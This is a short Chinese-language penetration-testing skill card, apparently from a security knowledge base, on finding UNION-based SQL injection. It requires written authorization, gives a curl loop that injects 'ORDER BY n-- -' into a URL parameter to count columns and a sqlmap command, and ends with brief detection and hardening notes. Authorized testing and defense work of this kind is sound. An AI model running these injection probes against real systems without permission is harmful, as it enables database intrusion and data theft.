---
title: "SQL 注入：UNION 联合查询"
severity: high
product: ""
versions: ""
ports: ""
keywords: "sql,注入,union,联合查询,next-gen,appsec,sqli-union-detect,md,联合查询｜web应用安全·发现阶段｜sql,——,发现与判定要点"
entry: "- 探测输出覆盖全部入口点，未发现处也记录『已检查』"
verified: false
sources: "HACKSEEK · next-gen/appsec/sqli-union-detect.md"
---

# SQL 注入：UNION 联合查询

> 域：Web应用安全 · 阶段：发现 · 难度：入门
> 定位：SQL 注入：UNION 联合查询 —— 发现与判定要点

## 目标与场景
列数对齐后直接回显数据，是效率最高的注入取数方式；核心是快速确定列数与回显位。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# ORDER BY 二分定列数
for n in 1 2 3 4 5 6 7 8 9 10; do curl -s "http://target/item?id=1 ORDER BY $n-- -" -o /dev/null -w "%{http_code} $n\n"; done
sqlmap -u 'http://target/item?id=1' --technique=U --batch
```

## 验证方法
- 探测输出覆盖全部入口点，未发现处也记录『已检查』

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：sqli-union
- 用 skill_search 检索：web
- 用 skill_search 检索：检测
